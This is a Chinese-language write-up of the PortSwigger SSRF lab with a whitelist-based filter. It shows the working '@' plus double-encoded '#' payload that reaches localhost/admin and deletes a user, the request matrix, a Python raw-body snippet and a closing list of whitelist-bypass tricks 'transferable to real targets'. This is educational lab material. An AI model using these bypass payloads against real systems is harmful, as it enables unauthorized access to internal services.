# SSRF-02：白名单 SSRF 用 `@` + 双重编码 `#` 绕过（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · SSRF with whitelist-based input filter |
| 实例 | `0a3200b5040efbe68045c632007f0037.web-security-academy.net` |
| 目标 | 让 `stockApi` 去访问 `http://localhost/admin` 并删掉 `carlos` |
| 结果 | **Solved**（`/admin` 200，`/admin/delete` 302） |
| 手法 | `http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos` |

## 一、接口与基线

`POST /product/stock`，参数 `stockApi`（表单里默认值是 `http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`）。

## 二、绕过矩阵（实测）

| stockApi | 响应 | 含义 |
|---|---|---|
| `http://127.0.0.1/` | `400 "External stock check host must be stock.weliketoshop.net"` | 解析出 hostname 做白名单 |
| `http://username@stock.weliketoshop.net/` | `500` | URL 解析器支持内嵌凭据，真去连了 `username` |
| `http://username#@stock.weliketoshop.net/` | `400` | 原始 `#` 被拦（或解析成 fragment，host 变空） |
| `http://localhost:80%2523@stock.weliketoshop.net/admin` | **`200` 管理面板** | 双重编码绕过成功 |
| `…/admin/delete?username=carlos` | **`302`** | 删除完成，实验 `Solved` |

## 三、为什么成立

校验与请求用了**两套 URL 解析**：

```
校验器：取 '@' 之后的 host → stock.weliketoshop.net ✅ 在白名单里
HTTP 客户端：把一次解码后的 '#' 当 fragment 起点 → 真正的 host 是 localhost:80
```

链路是「`%2523` → 服务端解码一次 → `%23` → HTTP 客户端再解码/解析 → `#` → 截断」，中间的 `@stock.weliketoshop.net/admin/delete?...` 全部变成 fragment，被客户端忽略。

## 四、这次踩的坑：表单编码多加一层

第一次用 `requests` 的 `data={"stockApi": api}`，库把 `%` 又编码成 `%25`，服务端收到的是 `%252523` —— **三层编码**，结果 `500`、不生效。

改成**裸 body** 才通：

```python
body = "stockApi=" + api          # 不做二次编码
s.post(url, data=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
```

判据：Burp 里手写的 `%2523` 是两层，任何自动编码的 HTTP 客户端都会再加一层，必须关掉。

## 五、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 白名单拦截生效 | `stockApi=http://127.0.0.1/` → 400 指定文案 |
| E2 | 内嵌凭据被接受 | `http://username@stock.weliketoshop.net/` → 500（连了 `username`） |
| E3 | 双重编码读到后台 | `http://localhost:80%2523@…/admin` → 200 面板 HTML |
| E4 | 删除并判分 | `…/admin/delete?username=carlos` → 302；首页 `Solved`（`runs/_data/m16_home.html`） |

## 六、可迁移到真实目标

```
① 先摸校验粒度：换 host、换端口、加 userinfo，看报错文案
② 白名单绕过的固定套件：
   userinfo   http://whitelisted@127.0.0.1/
   fragment   http://127.0.0.1#@whitelisted/
   双重编码   http://127.0.0.1:80%2523@whitelisted/
   子域后缀   http://whitelisted.evil.com / http://evil-whitelisted.com
   尾点/大小写 http://whitelisted.com. / http://WHITELISTED.COM
   反斜杠     http://whitelisted.com\@127.0.0.1/
   重定向     白名单域上的开放重定向 → 302 到内网
③ 关键是「校验用的解析器」和「发请求用的解析器」不是同一个 —— 找两者对 @ # ? \ 的差异
④ 自动化客户端会把 % 再编码一次，手工复现时用裸 body
```

## 七、教训

1. **白名单不是终点**：`@` 让校验看到白名单域名，`#` 让客户端连到内网，两个特性一拼就穿。
2. **双重编码是为了让「解密次数」错位**：校验层解一次，请求层再解一次，`#` 在第二层才出现。
3. **工具会帮倒忙**：form 编码多压一层 `%25`，把 payload 变成三层编码 —— 手工打点要控制编码层数。
4. **拿到 200 只是入口**：真正的战果是 `/admin/delete?username=carlos` 的 302 + 首页 Solved。
